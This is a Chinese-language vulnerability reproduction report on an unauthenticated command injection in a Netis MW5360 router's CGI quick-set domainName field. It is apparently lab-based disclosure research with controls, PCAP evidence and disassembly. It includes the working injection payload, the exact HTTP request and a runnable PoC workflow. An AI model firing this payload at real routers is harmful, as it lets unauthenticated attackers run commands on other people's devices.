# VULN-mw5360-27-cmdinj-quickset-domainname —— Netis MW5360 V1.0.1.7563 未授权快速设置 domainName 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的快速设置回调 `QuickAfter`（0x416b34，经 `skk_set` → `loop_set`
  的 `quick_set` 表项触发）把 MIB 里的 `domainName` 原样拼进一条 shell 命令：

  ```
  RunSystemCmd("echo '%s' > %s", domainName, "/proc/rtl_dnstrap/domain_name")
  ```

  值被单引号包住，但代码不检查、不转义单引号 —— 一个 `'` 即可闭合引号，后续内容由
  `/bin/sh` 执行（空格用 `${IFS}`）。**CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi?quick_set=1&domainName=<payload>`（表单字段放在
  QUERY_STRING 中；`skk_set` 在 QUERY_STRING 非空时只解析 query，不看 body）。
  全程不带 Cookie，`skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"` —— 未授权可达。
- 证据：
  - `evidence/VULN-mw5360-27-cmdinj-quickset-domainname.pcap` —— 76 帧真实抓包，
    sha256 `87576ded5b6ed4ab49447b549027124b9706f1c150232a7c10b5c9493a8068d6`，
    本次运行 nonce `RV-7b908e77d44458ba03b0bada`（PCAP 原始字节里出现 7 次）
  - `poc/vuln-mw5360-27-cmdinj-quickset-domainname.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 CGI 进程身份执行，读/写/执行可控）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里是 `flags=1`，
  `IGD_GetCgiHandler`（0x407900）在该镜像默认 MIB 下放行（与 VULN-mw5360-01 相同的认证边界）。
- **无需非默认配置**：容器出厂状态即可触发。
- **字段放 QUERY_STRING**：实测 `skk_set` 在 URL query 非空时只解析 query 串、忽略 POST body
  （query 为空时才读 body）。因此本 PoC 把 `quick_set=1&domainName=...` 全部放在 query 里，
  body 为空（Content-Length 0）——这同时让 payload 明文出现在 PCAP 的请求行里。
- **长度上限 31 字节**：MIB 的 `domainName` 记录（oid 0x159，pMib+0x9c）只有 0x20 字节
  （≤31 字符 + NUL），超长会被截断。本 PoC 的 payload 是 29 字符：
  `a';echo$IFS$HTTP_X_N>/tmp/q;#`
  （截断会破坏引号配对 —— 之前用 36 字符 payload 时 boa.log 报
  `/bin/sh: syntax error: unterminated quoted string`，无命令执行）。
- **nonce 由请求头带入 shell**：payload 借 CGI 环境变量 `$HTTP_X_N` 读请求头 `X-N` 的值，
  因此单条 29 字节 payload 就能把本次运行的 nonce 写进 `/tmp/q`，不需要把 27 字符 nonce 塞进
  长度受限的域名参数。`X-N` 与自动加的 `X-Repro-Nonce` 头都在本次 PCAP 里。
- **与已有条目不同根因**：VULN-mw5360-01..04 是 `skk_set` 的其它 setter（`tools_set`、
  `wps_set`、`wakeup_set`、`at_command`）。本条是 `quick_set` 的 f1 + f2（`QuickAfter`）回调
  链，字段 `domainName`，写入点 `skk_set.c` 0x5fd 的 `echo '%s' > %s`，与前者不同 handler、
  不同字段、不同 sink，故单独建条。
  （与 VULN-mw5360-07 同属 `QuickAfter` 函数，但那条是 `ssid2g` 的 Base64decode 栈溢出，
  本条是 `domainName` 的单引号 shell 注入，字段、机制、修复点都不同。）

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs；`/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static）
- 容器启动：`docker run -itdP --name mw5360_inj2_1 <镜像>`，
  `docker port mw5360_inj2_1 80/tcp` 得宿主端口 56333
- 容器内观测（lab 特有）：本镜像只 `EXPOSE 80/tcp`，因此 PoC 用
  `docker exec <容器> /hostbin/busybox sh -c "cat /tmp/q"` 读取容器内文件确认命令执行；
  该步骤只用于 lab 观测，真实设备上会被 shell 命令本身的副作用替代（命令里写的是设备路径）。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（基线要求：/tmp/q 不存在或不含本次 nonce）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_inj2_2 "$IMG"
PORT=$(docker port mw5360_inj2_2 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200：
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-27-cmdinj-quickset-domainname.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写入 MANIFEST 即为 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-27-cmdinj-quickset-domainname.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-27-cmdinj-quickset-domainname \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-27-cmdinj-quickset-domainname.pcap`，76 帧，28108 字节
- sha256：`87576ded5b6ed4ab49447b549027124b9706f1c150232a7c10b5c9493a8068d6`
- 本次运行 nonce：`RV-7b908e77d44458ba03b0bada`（`X-Repro-Nonce` 头 + `X-N` 头，PCAP 原始字节
  里共出现 7 次，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56333,http -Y http`，全部从 127.0.0.1 临时端口发往
  127.0.0.1:56333）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?...app=routerState` → frame 25: 200（未登录 `login_flag=0`）
  - frame 33: `POST /cgi-bin/skk_set.cgi?quick_set=1&domainName=netis.cc`（对照 1，body 为空）
    → frame 37: 200，body `["SUCCESS"]`
  - frame 45: `POST /cgi-bin/skk_set.cgi?quick_set=1&domainName=a%3Becho%24IFS%24HTTP_X_N%3E%2Ftmp%2Fq%3B%23`
    —— 即去掉 `'` 的 payload（对照 2），带 `X-N` 头 → frame 49: 200
  - frame 57: `POST ...domainName=a%27%3Becho%24IFS%24HTTP_X_N%3E%2Ftmp%2Fq%3B%23`
    —— 完整 payload 但不带 `X-N` 头（对照 3）→ frame 61: 200
  - frame 69: `POST ...domainName=a%27%3Becho%24IFS%24HTTP_X_N%3E%2Ftmp%2Fq%3B%23`
    —— 触发（带 `X-N: RV-7b908e77d44458ba03b0bada`）→ frame 73: 200，body `["SUCCESS"]`
  - frame 69 请求头节选：`X-N: RV-7b908e77d44458ba03b0bada` +
    `X-Repro-Nonce: RV-7b908e77d44458ba03b0bada`；响应 body `5b2253554343455353225d` = `["SUCCESS"]`

### 5.2 关键响应 / 产物

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: marker does not contain this run's nonce: marker=/tmp/q content='RV-aaaaaaaaaaaaaaaaaaaaaaaa'
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign domainName=netis.cc -> SUCCESS, no nonce in marker: HTTP 200 body='["SUCCESS"]' marker='RV-aaaaaaaaaaaaaaaaaaaaaaaa'
[PASS] control: payload without apostrophe (quoted) writes no nonce: HTTP 200 body='["SUCCESS"]' marker='RV-aaaaaaaaaaaaaaaaaaaaaaaa'
[PASS] control: trigger payload without X-N header writes no nonce: HTTP 200 body='["SUCCESS"]' marker=''
trigger: POST /cgi-bin/skk_set.cgi?quick_set=1&domainName=a';echo$IFS$HTTP_X_N>/tmp/q;# + X-N header -> HTTP 200 body='["SUCCESS"]'
[PASS] trigger: OS command executed - marker /tmp/q contains the nonce: HTTP 200 marker=/tmp/q content='RV-7b908e77d44458ba03b0bada'
REPRO_VERDICT: PASS ...
```

（`baseline` 打印的 `RV-aaaaaaaaaaaaaaaaaaaaaaaa` 是本容器上一次手工验证留下的旧内容，
与本次 nonce 不同，判定为通过；全新容器里该文件不存在。）

触发后 `skk_get.cgi?...app=routerState` 的 JSON 里 `"domainName":"a';echo$IFS$HTTP_X_N>/tmp/q;#"`
—— 证明提交的字段确实被写进了 MIB 的 domainName（pMib+0x9c，oid 0x159），
`QuickAfter` 再用 `apmib_get(0x159)` 读回并送进 `RunSystemCmd`。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 setter 表 0x43b2a0
  （20 字节表项 `{name, f1, f2, f3, f4}`）。`quick_set` 表项：f1 = `quick_set`（0x416880），
  f2 = `QuickAfter`（0x416b34）。
- `loop_set` 对命中的表项：先调 f1(params, name)；再 `setTblList`（0x41653c）→ `loop_setTbl`
  （0x41552c）把表单字段按描述符写入 MIB（`domainName` → oid 0x159，pMib+0x9c，0x20 字节）；
  随后调 f2(params, f3)。
- `QuickAfter`（0x416b34）在 0x416c70..0x416ccc：
  - 0x416c70：`memset($fp+0x2c, 0, 0x80)`
  - 0x416c8c：`apmib_get(0x159, $fp+0x2c)` —— 读回 domainName
  - 0x416ca0..0x416ccc：`RunSystemCmd(0x427bfc = "echo '%s' > %s", $fp+0x2c,
    0x427c0c = "/proc/rtl_dnstrap/domain_name")`，日志标记 `skk_set.c` / `QuickAfter` / 行号 0x5fd
- `RunSystemCmd`（PLT 0x42a3a0，libapmib 0xd244）：`vsnprintf(buf, 0x400, fmt, ...)` 后
  `system(buf)`。`%s` 被单引号包住，但没有任何单引号转义/黑名单 —— 0x27 直接闭合引号。
- skk_get 的渲染器在 0x41201c..0x412034 读 `pMib+0x9c` 打印 `"domainName":"%s"`，与上面的
  MIB 偏移一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/q` | 不含本次 nonce | 旧内容 `RV-aaaa…`，不含 nonce |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `quick_set=1&domainName=netis.cc` | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 不变 |
| 对照 2 | 无 `'` 的 payload `a;echo$IFS$HTTP_X_N>/tmp/q;#` + `X-N` | 引号未闭合，`;` 只是 echo 的字面量，无 nonce | `["SUCCESS"]`，marker 不变 |
| 对照 3 | 完整 payload 但不带 `X-N` 头 | `$HTTP_X_N` 为空，`echo > /tmp/q`，无 nonce | `["SUCCESS"]`，marker 为单个换行 |
| 触发 | `quick_set=1&domainName=a';echo$IFS$HTTP_X_N>/tmp/q;#` + `X-N: <nonce>` | `/tmp/q` 内容 = nonce | `["SUCCESS"]`，`/tmp/q` = `RV-7b908e77d44458ba03b0bada` |

判定：同时满足「对照不落 nonce + 触发后 `/tmp/q` 精确等于本次 nonce + PCAP 含本次 nonce」→ PASS
（`repro-verify.sh` 严格判读）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上 `/proc/rtl_dnstrap`
  是否存在、`/bin/sh` 是否同样展开 `${IFS}` 未测。
- **真实设备上命令的落点**：lab 里命令写 `/tmp/q`；真机上 payload 只有 31 字节预算，
  能执行的命令长度有限（例如单条 `echo`/`cp`/`wget` 可行，多命令需换行或管道拼接）。
- **未枚举 `domainName` 之外的 `quick_set` 字段**：`quick_set` f1 还处理其它字段；
  `QuickAfter` 里还有 `usb3gEnabled/usb3gPinCode/usb3gApn`（0x416b50..0x416be0 的
  `%s > /dev/console` 调用）和 `ssid2g`（VULN-07 已定的 Base64decode 溢出）——本轮没有逐一
  对它们做注入测试。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **未测 MIB 持久化影响**：`domainName` 写入 MIB 后是否落盘（apmib 保存到 flash）以及是否
  影响后续启动未测。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-01-cmdinj-settools.md`（同 `skk_set` 家族的
  `tools_set` 命令注入）、`REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（同 `QuickAfter`
  的 `ssid2g` 栈溢出）、`REPORT-VULN-mw5360-24-stkof-loopgettbl-domainname.md`
  （同 `domainName` 字段经 `skk_get` 的溢出，另一条路径）
